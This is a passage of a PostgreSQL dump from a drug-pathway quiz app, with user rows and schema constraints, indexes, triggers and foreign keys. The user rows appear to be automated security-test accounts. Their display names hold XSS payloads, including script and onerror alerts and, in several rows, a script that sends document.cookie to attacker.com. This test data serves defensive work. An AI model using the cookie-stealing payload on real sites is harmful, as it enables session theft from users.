usr-535b687d281768f2	\N	sec_xss_1792675038042_cheb@test.local	"><script>document.location='http://attacker.com/steal?c='+document.cookie</script>	\N	learner	2026-10-22 18:47:18.149071+05:30	2026-10-22 18:47:18.149071+05:30	5649514876ca247f285c075af00b51d5:6c82357135549980f5b7be7778d87c0a4c3c1aab3d45d72169f0b4a63c93cfcd4d90737b536bffb1e880da274a375ebd9a4294f603e061e464da30e6cffaa768
usr-27c34039f99e46ba	\N	sec_escalate_1792676433401@test.local	Escalation Attacker	\N	learner	2026-10-22 19:10:33.502668+05:30	2026-10-22 19:10:33.502668+05:30	5929cf2b3e25db51fddec40242553781:a5002926fa4ffdf72fd695d0198f39a53f751d2bb3eb33323264c19a865c254be0e572779e1e7e7f75ac782a4c33185d1277e5098daa33e95be845a83934b1b8
usr-497f2a2da01bcd6d	\N	sec_xss_1792676433603_ynj2@test.local	<script>alert('XSS-1')</script>	\N	learner	2026-10-22 19:10:33.710986+05:30	2026-10-22 19:10:33.710986+05:30	75d24e4af46cc32db838ba0d3d6fb96e:8d65d1135e7789e9b7e4b8e733029f1de858820dc1e2825ed908aca3a7966bee7223699119d90b67456813f40d8159eae993de7168244c03e8d007ee0abb07fd
usr-cc2794901c7b73a4	\N	sec_xss_1792676433713_ko2n@test.local	<img src=x onerror=alert('XSS-2')>	\N	learner	2026-10-22 19:10:33.817053+05:30	2026-10-22 19:10:33.817053+05:30	d77651ef8d3ca8c845c3515c377b34f9:ee395edbbec41ecfee0bd8c9dc858d47909352713c451731f8fc946adbebb4b6b5796c630a42d7e2aff9cb23d5b9cd1b6f789aacba5d22526dcf2de03e930bba
usr-7009a1b25e159632	\N	sec_xss_1792676433819_tnbl@test.local	<svg/onload=alert('XSS-3')>	\N	learner	2026-10-22 19:10:33.924011+05:30	2026-10-22 19:10:33.924011+05:30	ba8b78fc1ce15a51af99f6e24df2e9ee:e8855daf993e83abeb8bc0846849b4c3473da6022c3cdccce704852f19fbd729b02113112e22d5fbe6820551ccaaf6984362fdfd2387b3a3449efa23483f3043
usr-20715b30ec202203	\N	sec_xss_1792676433926_fsgs@test.local	javascript:alert('XSS-4')	\N	learner	2026-10-22 19:10:34.02011+05:30	2026-10-22 19:10:34.02011+05:30	3dc7ee7d57ec4a2e27e63a30a78867f5:db29c7ad48de8c07dc21704c7728a3e15a2eaf962ebbeb6bf1888c76da58034f0f838edc572e5cdcf6d33d58ba70ab4a41b78c8acc6da83fb65be4f6c9b80dec
usr-4e2bfeba2374449f	\N	sec_xss_1792676434022_lwu5@test.local	<iframe src="javascript:alert('XSS-5')"></iframe>	\N	learner	2026-10-22 19:10:34.102531+05:30	2026-10-22 19:10:34.102531+05:30	540427d1c92fb74b32e79ca60f16e11f:9f53cf99bb10d373a5a225d8d064d100093fdd9c1ac3b9f9d46dbadae2d4d0d580ec7dbb760d8da244eeb664f38c9632dfe734c4beee334610647f5450d83fe3
usr-a54de6892cee3852	\N	sec_xss_1792676434104_duzs@test.local	"><script>document.location='http://attacker.com/steal?c='+document.cookie</script>	\N	learner	2026-10-22 19:10:34.201034+05:30	2026-10-22 19:10:34.201034+05:30	d0e0cde6431ec5b62fce3ea8c8e1d175:8f256686748796a1f3c18c5112a9d1ca7c5fcf8188f2683ed0065d1ee0bfd274ffdbd40e2b318432ead689f917790f26b398c6e1dec680091d27c0b1b4f50468
usr-9fe6fca117c63989	\N	sec_escalate_1792682625911@test.local	Escalation Attacker	\N	learner	2026-10-22 20:53:46.01442+05:30	2026-10-22 20:53:46.01442+05:30	9804e6f0a16d55dcaf7efa6668838e4f:37e253605227266552f13a518dd6e61410447531f6d1f9bfe722456de10ed69455538f5ae6d9299459190f58378fe66b0cb9ed71dddc719e7efb3e4a88b44801
usr-c0afda0360c10865	\N	sec_xss_1792682626124_nefg@test.local	<script>alert('XSS-1')</script>	\N	learner	2026-10-22 20:53:46.252085+05:30	2026-10-22 20:53:46.252085+05:30	482548b9bbbdeb2a09b90ea3807c849e:a9d8b148da5c33096c6e212b493ae4be494dc335173b21f62dcb54743f7ce6597ac8a7bf83572d8a8a22bf16311793849619e29c259919671e81e3209efcad25
usr-64095fb622b41ff3	\N	sec_xss_1792682626273_brqn@test.local	<img src=x onerror=alert('XSS-2')>	\N	learner	2026-10-22 20:53:46.399109+05:30	2026-10-22 20:53:46.399109+05:30	86c5d933c00cd08884695fa3336905a0:fa6c01f3297d0451d137b114a07596bcfcb5b7716ef2228c0fd18d0cce98361b863ba8f44448f4c86b58beb39b4ab460b4ced86565eaba54c961f4b1970bb55e
usr-c3f1d092f7befe2a	\N	sec_xss_1792682626420_0719@test.local	<svg/onload=alert('XSS-3')>	\N	learner	2026-10-22 20:53:46.547083+05:30	2026-10-22 20:53:46.547083+05:30	1e2e8d333940ec9486634ac275758205:c3eadfd0a80cbeb7eee7a51ee348ad5b0b86c2e048f7c95140f4202be7170037fac738067aa7a1a3cc726e43626d8ed60dc0038805efea9c9e74e5d21b9814fb
usr-939f9399c187fd3c	\N	sec_xss_1792682626570_39a5@test.local	javascript:alert('XSS-4')	\N	learner	2026-10-22 20:53:46.69139+05:30	2026-10-22 20:53:46.69139+05:30	96de6181a7a6643186608e3fdac7d26f:41871708e6917a8775b533dad3c024a0fa96604d53a6c10b44538e6b90bb3479e4d358474a3cdd99b19a538f653f5a3aa8bcc20c811b0d44d3aa7083fdac0359
usr-d00e82b53eadaf2d	\N	sec_xss_1792682626712_ingu@test.local	<iframe src="javascript:alert('XSS-5')"></iframe>	\N	learner	2026-10-22 20:53:46.817719+05:30	2026-10-22 20:53:46.817719+05:30	b35791d96372ee90804c5ba2c2a639d8:429e36f41ff0a16801a350d3b4655ffc0f4cc8e370e7a8b94fe1284f23b2c61c600d0f96632bf8f0808ebc513e45d8831529c072596eb5f1df1d12ba70ec2091
usr-a9fdbf9d55ed72e3	\N	sec_xss_1792682626828_le0o@test.local	"><script>document.location='http://attacker.com/steal?c='+document.cookie</script>	\N	learner	2026-10-22 20:53:46.938731+05:30	2026-10-22 20:53:46.938731+05:30	7e4cde3da63128a877c9b6f1c291891d:7ad93c14acd2aa7de0d4d1bd46423f790fc8ac6849c03e489193498619add9b410aeeb59b9d63276f7db3b75a90b7a27262972c4d424cca3c654f470405fd191
usr-d91029411a456ed3	\N	sec_escalate_1792683529575@test.local	Escalation Attacker	\N	learner	2026-10-22 21:08:49.708055+05:30	2026-10-22 21:08:49.708055+05:30	b0d88db882631eb135572975d55250f7:87074712a22499395fc3b82b055e4a67f539a9512ca3646bf9f9ea86b743d66c8fb7ed068ee15e74237c183a663edd4895f8d59d6139e6239a1f9e7fc003c375
usr-664fbce6d2a24001	\N	sec_xss_1792683529830_r9qe@test.local	<script>alert('XSS-1')</script>	\N	learner	2026-10-22 21:08:49.950051+05:30	2026-10-22 21:08:49.950051+05:30	ff67b18acc48e101f249ee6b41888524:8463173696846da9714dac0b457fb6e434b6ab74daeee50c3abc542c8d744a9c16d270600069d3584e331656b42c49ee1df0da7f2ac7e426a82a09e89e6ac03e
usr-59ae220b58d6b0a9	\N	sec_xss_1792683529953_1pn1@test.local	<img src=x onerror=alert('XSS-2')>	\N	learner	2026-10-22 21:08:50.079706+05:30	2026-10-22 21:08:50.079706+05:30	7f5547e29aa9cca56982fef89636d3b7:a7ac7a0fce5650d6a12de281c83f119ae445f6216bb5f5200be0f8f4dfde980cc2bfa30df965f19fc31cca2f3fad8ef2cf2dd7f64acb9d32070eea4d997ad38e
usr-c48263698e761970	\N	sec_xss_1792683530082_32tw@test.local	<svg/onload=alert('XSS-3')>	\N	learner	2026-10-22 21:08:50.206201+05:30	2026-10-22 21:08:50.206201+05:30	ca64275920ebc791ac99e559f7b3e51c:26f608a1fbe03872f2b9c8f28d8b4a035b1da481ec2134c27ff249f91fdeef3cea43dda423fc1d808c65c5230bcd09e54dbf313f53da263484ace197858fb9b0
usr-e92efb406024db71	\N	sec_xss_1792683530227_fgt5@test.local	javascript:alert('XSS-4')	\N	learner	2026-10-22 21:08:50.351098+05:30	2026-10-22 21:08:50.351098+05:30	b25f52b5ab704eba4a9bcc81b96daaa7:a66246d101fcdd5171d3769eecb351b295a9528931f9837c83dcdc1d664b348de530b4f7d1c409240718494b441b8e60f9fc98a50ba42b203e0f41ee78819e08
usr-6bfddd48bb12f954	\N	sec_xss_1792683530371_ugzu@test.local	<iframe src="javascript:alert('XSS-5')"></iframe>	\N	learner	2026-10-22 21:08:50.49073+05:30	2026-10-22 21:08:50.49073+05:30	0dd9414098e242b7ee91884a82d4a79e:f9514c0358df4872b0eb12b6758dfc348f8a5196c9c50956dfb23c5687101bf9f44734fc930e3d9906423e98f164c5887ce46ef6771f9cc9fcfdf3e9245926c7
usr-065dc68bf8924eae	\N	sec_xss_1792683530512_1i2e@test.local	"><script>document.location='http://attacker.com/steal?c='+document.cookie</script>	\N	learner	2026-10-22 21:08:50.633847+05:30	2026-10-22 21:08:50.633847+05:30	daa0e7e86a24d9b5b9d05435e72da1b1:05f1639f63e3865f03273257737c957b6e5c1673f3c330e36c33013d525820cf560c4149890a01986c772e29cb7831a9573228d973655f42d0d05ba6777a3b16
usr-91ceabaf4683b60e	\N	sec_escalate_1792685456036@test.local	Escalation Attacker	\N	learner	2026-10-22 21:40:56.08593+05:30	2026-10-22 21:40:56.08593+05:30	adf1d4a2da14630bfe6c345f6caca3d1:e1982c9a5c74126bc8a3299e9aaa7cca43e526241179ed40f2b3572b3b4e0215b056e02fc40df52f2d2b63fd65dbf82f292abade3a3f895ec68c28640e847574
usr-0a6e7272b2248cc4	\N	sec_xss_1792685456120_onmf@test.local	<script>alert('XSS-1')</script>	\N	learner	2026-10-22 21:40:56.170308+05:30	2026-10-22 21:40:56.170308+05:30	1f661e6e41e7c6ad6dd2ebf3fbf0e2f1:8b5e2c4e2c04ae6458086d502fd0f26fc47fb55545fce1575c3770e829a13c2a056ec7cc02c9700a7184c0491627591bcd04dea062e4c3d89237715d62228d6b
usr-99ffdb4e47eee7c4	\N	sec_xss_1792685456171_v05e@test.local	<img src=x onerror=alert('XSS-2')>	\N	learner	2026-10-22 21:40:56.22007+05:30	2026-10-22 21:40:56.22007+05:30	76089016996081a7c1ab2e1217715ee2:bfff202f1a6b5986ade0bc4478f8b4012d2026a3917adcef6d05d654a1a7f134cf95da2faf1d1949636ee5a94bb431fb95d44e441e7aecac9ad7426d5ee8530d
usr-91b80dda18ffa283	\N	sec_xss_1792685456221_rzxt@test.local	<svg/onload=alert('XSS-3')>	\N	learner	2026-10-22 21:40:56.270621+05:30	2026-10-22 21:40:56.270621+05:30	d58e426248eb16d55e7d599c0f52de7f:6d79dadec726a364dd701560ecabc7077579bf7cf217868f3e1d83eb0fee10b3ed22086fb27e162066eb616611aedfa19cd3f96a003ec14f011a4bbfc8323c1b
usr-41c89bfbb2aef5a3	\N	sec_xss_1792685456271_bnng@test.local	javascript:alert('XSS-4')	\N	learner	2026-10-22 21:40:56.327406+05:30	2026-10-22 21:40:56.327406+05:30	5e3e170362ba30a71c8feac8ee3f567a:6f6c1fad98068e7eb1855ba050a22d5617eaf6c24cc33d177dd72aaf49f38f3d4b0ec216340e0d030bc24a60a66485dfb1f6c469ead06bf96f055e9af4e6c9e8
usr-352dccdbdcf0eab7	\N	sec_xss_1792685456329_r0r1@test.local	<iframe src="javascript:alert('XSS-5')"></iframe>	\N	learner	2026-10-22 21:40:56.3791+05:30	2026-10-22 21:40:56.3791+05:30	d8c3c3bafe2db741898fc75f5fdeecb9:ee779c998915eb752fcd3646786e15a7b65f51a52c33e88e44c998fc77483e6702ea734691a67a8857775f6053dd09a5e144c896c8e8ff6e0ac6fc1166c177d2
usr-2ecd4e04eb42c6bd	\N	sec_xss_1792685456380_1yyz@test.local	"><script>document.location='http://attacker.com/steal?c='+document.cookie</script>	\N	learner	2026-10-22 21:40:56.43393+05:30	2026-10-22 21:40:56.43393+05:30	b6b3874847c63606ced7c4d876125dd7:dc4bf2bb727978f6ebb4834f2cee840b416b1ce23ac326c15e51e3e868f9c42096bfa6147b4efb015a09e5c9ad28bef419dadab7ed66ba08b24d46b8d72b7e5d
\.


--
-- Name: schema_migrations_id_seq; Type: SEQUENCE SET; Schema: public; Owner: -
--

SELECT pg_catalog.setval('public.schema_migrations_id_seq', 38, true);


--
-- Name: drugs drugs_name_key; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.drugs
    ADD CONSTRAINT drugs_name_key UNIQUE (name);


--
-- Name: drugs drugs_pkey; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.drugs
    ADD CONSTRAINT drugs_pkey PRIMARY KEY (id);


--
-- Name: node_content node_content_node_id_key; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.node_content
    ADD CONSTRAINT node_content_node_id_key UNIQUE (node_id);


--
-- Name: node_content node_content_pkey; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.node_content
    ADD CONSTRAINT node_content_pkey PRIMARY KEY (id);


--
-- Name: node_variations node_variations_pkey; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.node_variations
    ADD CONSTRAINT node_variations_pkey PRIMARY KEY (id);


--
-- Name: pathway_edges pathway_edges_pkey; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.pathway_edges
    ADD CONSTRAINT pathway_edges_pkey PRIMARY KEY (id);


--
-- Name: pathway_nodes pathway_nodes_pkey; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.pathway_nodes
    ADD CONSTRAINT pathway_nodes_pkey PRIMARY KEY (id);


--
-- Name: pathway_variations pathway_variations_pkey; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.pathway_variations
    ADD CONSTRAINT pathway_variations_pkey PRIMARY KEY (id);


--
-- Name: pathways pathways_pkey; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.pathways
    ADD CONSTRAINT pathways_pkey PRIMARY KEY (id);


--
-- Name: quiz_attempt_answers quiz_attempt_answers_pkey; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.quiz_attempt_answers
    ADD CONSTRAINT quiz_attempt_answers_pkey PRIMARY KEY (id);


--
-- Name: quiz_attempts quiz_attempts_pkey; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.quiz_attempts
    ADD CONSTRAINT quiz_attempts_pkey PRIMARY KEY (id);


--
-- Name: quiz_options quiz_options_pkey; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.quiz_options
    ADD CONSTRAINT quiz_options_pkey PRIMARY KEY (id);


--
-- Name: quiz_questions quiz_questions_pkey; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.quiz_questions
    ADD CONSTRAINT quiz_questions_pkey PRIMARY KEY (id);


--
-- Name: quizzes quizzes_pkey; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.quizzes
    ADD CONSTRAINT quizzes_pkey PRIMARY KEY (id);


--
-- Name: schema_migrations schema_migrations_name_key; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.schema_migrations
    ADD CONSTRAINT schema_migrations_name_key UNIQUE (name);


--
-- Name: schema_migrations schema_migrations_pkey; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.schema_migrations
    ADD CONSTRAINT schema_migrations_pkey PRIMARY KEY (id);


--
-- Name: system_metadata system_metadata_pkey; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.system_metadata
    ADD CONSTRAINT system_metadata_pkey PRIMARY KEY (key);


--
-- Name: node_variations uq_node_variations_node_condition; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.node_variations
    ADD CONSTRAINT uq_node_variations_node_condition UNIQUE (node_id, condition);


--
-- Name: pathway_edges uq_pathway_edges_unique_directed; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.pathway_edges
    ADD CONSTRAINT uq_pathway_edges_unique_directed UNIQUE (pathway_id, from_node_id, to_node_id);


--
-- Name: pathway_nodes uq_pathway_nodes_order; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.pathway_nodes
    ADD CONSTRAINT uq_pathway_nodes_order UNIQUE (pathway_id, node_order);


--
-- Name: pathway_nodes uq_pathway_nodes_pathway_id_id; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.pathway_nodes
    ADD CONSTRAINT uq_pathway_nodes_pathway_id_id UNIQUE (pathway_id, id);


--
-- Name: pathway_variations uq_pathway_variations_pathway_condition; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.pathway_variations
    ADD CONSTRAINT uq_pathway_variations_pathway_condition UNIQUE (pathway_id, condition);


--
-- Name: pathways uq_pathways_drug_name; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.pathways
    ADD CONSTRAINT uq_pathways_drug_name UNIQUE (drug_id, name);


--
-- Name: quiz_options uq_quiz_options_question_id_id; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.quiz_options
    ADD CONSTRAINT uq_quiz_options_question_id_id UNIQUE (question_id, id);


--
-- Name: quiz_questions uq_quiz_questions_order; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.quiz_questions
    ADD CONSTRAINT uq_quiz_questions_order UNIQUE (quiz_id, question_order);


--
-- Name: quiz_questions uq_quiz_questions_quiz_id_id; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.quiz_questions
    ADD CONSTRAINT uq_quiz_questions_quiz_id_id UNIQUE (quiz_id, id);


--
-- Name: quizzes uq_quizzes_drug; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.quizzes
    ADD CONSTRAINT uq_quizzes_drug UNIQUE (drug_id);


--
-- Name: user_progress uq_user_progress_user_drug; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.user_progress
    ADD CONSTRAINT uq_user_progress_user_drug UNIQUE (user_id, drug_id);


--
-- Name: user_progress user_progress_pkey; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.user_progress
    ADD CONSTRAINT user_progress_pkey PRIMARY KEY (id);


--
-- Name: users users_email_key; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.users
    ADD CONSTRAINT users_email_key UNIQUE (email);


--
-- Name: users users_google_id_key; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.users
    ADD CONSTRAINT users_google_id_key UNIQUE (google_id);


--
-- Name: users users_pkey; Type: CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.users
    ADD CONSTRAINT users_pkey PRIMARY KEY (id);


--
-- Name: idx_pathway_edges_incoming; Type: INDEX; Schema: public; Owner: -
--

CREATE INDEX idx_pathway_edges_incoming ON public.pathway_edges USING btree (pathway_id, to_node_id);


--
-- Name: idx_quiz_attempt_answers_attempt; Type: INDEX; Schema: public; Owner: -
--

CREATE INDEX idx_quiz_attempt_answers_attempt ON public.quiz_attempt_answers USING btree (attempt_id);


--
-- Name: idx_quiz_attempts_quiz; Type: INDEX; Schema: public; Owner: -
--

CREATE INDEX idx_quiz_attempts_quiz ON public.quiz_attempts USING btree (quiz_id);


--
-- Name: idx_quiz_attempts_user; Type: INDEX; Schema: public; Owner: -
--

CREATE INDEX idx_quiz_attempts_user ON public.quiz_attempts USING btree (user_id) WHERE (user_id IS NOT NULL);


--
-- Name: idx_user_progress_user; Type: INDEX; Schema: public; Owner: -
--

CREATE INDEX idx_user_progress_user ON public.user_progress USING btree (user_id);


--
-- Name: idx_users_email; Type: INDEX; Schema: public; Owner: -
--

CREATE INDEX idx_users_email ON public.users USING btree (email);


--
-- Name: idx_users_google_id; Type: INDEX; Schema: public; Owner: -
--

CREATE INDEX idx_users_google_id ON public.users USING btree (google_id);


--
-- Name: drugs trg_drugs_updated_at; Type: TRIGGER; Schema: public; Owner: -
--

CREATE TRIGGER trg_drugs_updated_at BEFORE UPDATE ON public.drugs FOR EACH ROW EXECUTE FUNCTION public.set_updated_at_timestamp();


--
-- Name: node_content trg_node_content_updated_at; Type: TRIGGER; Schema: public; Owner: -
--

CREATE TRIGGER trg_node_content_updated_at BEFORE UPDATE ON public.node_content FOR EACH ROW EXECUTE FUNCTION public.set_updated_at_timestamp();


--
-- Name: node_variations trg_node_variations_updated_at; Type: TRIGGER; Schema: public; Owner: -
--

CREATE TRIGGER trg_node_variations_updated_at BEFORE UPDATE ON public.node_variations FOR EACH ROW EXECUTE FUNCTION public.set_updated_at_timestamp();


--
-- Name: pathway_edges trg_pathway_edges_updated_at; Type: TRIGGER; Schema: public; Owner: -
--

CREATE TRIGGER trg_pathway_edges_updated_at BEFORE UPDATE ON public.pathway_edges FOR EACH ROW EXECUTE FUNCTION public.set_updated_at_timestamp();


--
-- Name: pathway_nodes trg_pathway_nodes_updated_at; Type: TRIGGER; Schema: public; Owner: -
--

CREATE TRIGGER trg_pathway_nodes_updated_at BEFORE UPDATE ON public.pathway_nodes FOR EACH ROW EXECUTE FUNCTION public.set_updated_at_timestamp();


--
-- Name: pathway_variations trg_pathway_variations_updated_at; Type: TRIGGER; Schema: public; Owner: -
--

CREATE TRIGGER trg_pathway_variations_updated_at BEFORE UPDATE ON public.pathway_variations FOR EACH ROW EXECUTE FUNCTION public.set_updated_at_timestamp();


--
-- Name: pathways trg_pathways_updated_at; Type: TRIGGER; Schema: public; Owner: -
--

CREATE TRIGGER trg_pathways_updated_at BEFORE UPDATE ON public.pathways FOR EACH ROW EXECUTE FUNCTION public.set_updated_at_timestamp();


--
-- Name: quiz_options trg_quiz_options_updated_at; Type: TRIGGER; Schema: public; Owner: -
--

CREATE TRIGGER trg_quiz_options_updated_at BEFORE UPDATE ON public.quiz_options FOR EACH ROW EXECUTE FUNCTION public.set_updated_at_timestamp();


--
-- Name: quiz_questions trg_quiz_questions_updated_at; Type: TRIGGER; Schema: public; Owner: -
--

CREATE TRIGGER trg_quiz_questions_updated_at BEFORE UPDATE ON public.quiz_questions FOR EACH ROW EXECUTE FUNCTION public.set_updated_at_timestamp();


--
-- Name: quizzes trg_quizzes_updated_at; Type: TRIGGER; Schema: public; Owner: -
--

CREATE TRIGGER trg_quizzes_updated_at BEFORE UPDATE ON public.quizzes FOR EACH ROW EXECUTE FUNCTION public.set_updated_at_timestamp();


--
-- Name: user_progress trg_user_progress_updated_at; Type: TRIGGER; Schema: public; Owner: -
--

CREATE TRIGGER trg_user_progress_updated_at BEFORE UPDATE ON public.user_progress FOR EACH ROW EXECUTE FUNCTION public.set_updated_at_timestamp();


--
-- Name: users trg_users_updated_at; Type: TRIGGER; Schema: public; Owner: -
--

CREATE TRIGGER trg_users_updated_at BEFORE UPDATE ON public.users FOR EACH ROW EXECUTE FUNCTION public.set_updated_at_timestamp();


--
-- Name: quiz_attempt_answers fk_attempt_answers_question_option; Type: FK CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.quiz_attempt_answers
    ADD CONSTRAINT fk_attempt_answers_question_option FOREIGN KEY (question_id, selected_option_id) REFERENCES public.quiz_options(question_id, id) ON DELETE CASCADE;


--
-- Name: pathway_edges fk_pathway_edges_from_node; Type: FK CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.pathway_edges
    ADD CONSTRAINT fk_pathway_edges_from_node FOREIGN KEY (pathway_id, from_node_id) REFERENCES public.pathway_nodes(pathway_id, id) ON DELETE CASCADE;


--
-- Name: pathway_edges fk_pathway_edges_pathway; Type: FK CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.pathway_edges
    ADD CONSTRAINT fk_pathway_edges_pathway FOREIGN KEY (pathway_id) REFERENCES public.pathways(id) ON DELETE CASCADE;


--
-- Name: pathway_edges fk_pathway_edges_to_node; Type: FK CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.pathway_edges
    ADD CONSTRAINT fk_pathway_edges_to_node FOREIGN KEY (pathway_id, to_node_id) REFERENCES public.pathway_nodes(pathway_id, id) ON DELETE CASCADE;


--
-- Name: node_content node_content_node_id_fkey; Type: FK CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.node_content
    ADD CONSTRAINT node_content_node_id_fkey FOREIGN KEY (node_id) REFERENCES public.pathway_nodes(id) ON DELETE CASCADE;


--
-- Name: node_variations node_variations_node_id_fkey; Type: FK CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.node_variations
    ADD CONSTRAINT node_variations_node_id_fkey FOREIGN KEY (node_id) REFERENCES public.pathway_nodes(id) ON DELETE CASCADE;


--
-- Name: pathway_nodes pathway_nodes_pathway_id_fkey; Type: FK CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.pathway_nodes
    ADD CONSTRAINT pathway_nodes_pathway_id_fkey FOREIGN KEY (pathway_id) REFERENCES public.pathways(id) ON DELETE CASCADE;


--
-- Name: pathway_variations pathway_variations_pathway_id_fkey; Type: FK CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.pathway_variations
    ADD CONSTRAINT pathway_variations_pathway_id_fkey FOREIGN KEY (pathway_id) REFERENCES public.pathways(id) ON DELETE CASCADE;


--
-- Name: pathways pathways_drug_id_fkey; Type: FK CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.pathways
    ADD CONSTRAINT pathways_drug_id_fkey FOREIGN KEY (drug_id) REFERENCES public.drugs(id) ON DELETE CASCADE;


--
-- Name: quiz_attempt_answers quiz_attempt_answers_attempt_id_fkey; Type: FK CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.quiz_attempt_answers
    ADD CONSTRAINT quiz_attempt_answers_attempt_id_fkey FOREIGN KEY (attempt_id) REFERENCES public.quiz_attempts(id) ON DELETE CASCADE;


--
-- Name: quiz_attempts quiz_attempts_quiz_id_fkey; Type: FK CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.quiz_attempts
    ADD CONSTRAINT quiz_attempts_quiz_id_fkey FOREIGN KEY (quiz_id) REFERENCES public.quizzes(id) ON DELETE CASCADE;


--
-- Name: quiz_options quiz_options_question_id_fkey; Type: FK CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.quiz_options
    ADD CONSTRAINT quiz_options_question_id_fkey FOREIGN KEY (question_id) REFERENCES public.quiz_questions(id) ON DELETE CASCADE;


--
-- Name: quiz_questions quiz_questions_quiz_id_fkey; Type: FK CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.quiz_questions
    ADD CONSTRAINT quiz_questions_quiz_id_fkey FOREIGN KEY (quiz_id) REFERENCES public.quizzes(id) ON DELETE CASCADE;


--
-- Name: quizzes quizzes_drug_id_fkey; Type: FK CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.quizzes
    ADD CONSTRAINT quizzes_drug_id_fkey FOREIGN KEY (drug_id) REFERENCES public.drugs(id) ON DELETE CASCADE;


--
-- Name: user_progress user_progress_drug_id_fkey; Type: FK CONSTRAINT; Schema: public; Owner: -
--

ALTER TABLE ONLY public.user_progress
    ADD CONSTRAINT user_progress_drug_id_fkey FOREIGN KEY (drug_id) REFERENCES public.drugs(id) ON DELETE CASCADE;


--
-- PostgreSQL database dump complete
--

\unrestrict A40HvqcGawW4ZzMcSbSRCvdqIWWhUT1kJsmXbMaJJQakswElWipbPwL6pBVLBuq

